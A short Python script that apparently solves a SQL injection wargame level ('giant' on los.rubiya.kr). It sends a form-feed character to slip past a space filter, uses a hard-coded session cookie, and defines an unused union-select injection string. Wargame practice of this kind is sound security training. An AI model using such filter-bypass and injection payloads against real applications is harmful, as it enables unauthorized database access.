import requests

url = "https://los.rubiya.kr/chall/giant_18a08c3be1d1753de0cb157703f75a5e.php"

payload = "' union select 'admin' #"

res = requests.get(url, params={
    'shit': '\x0c'
}, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

if 'clear' in res.text.lower():
    print("> Success")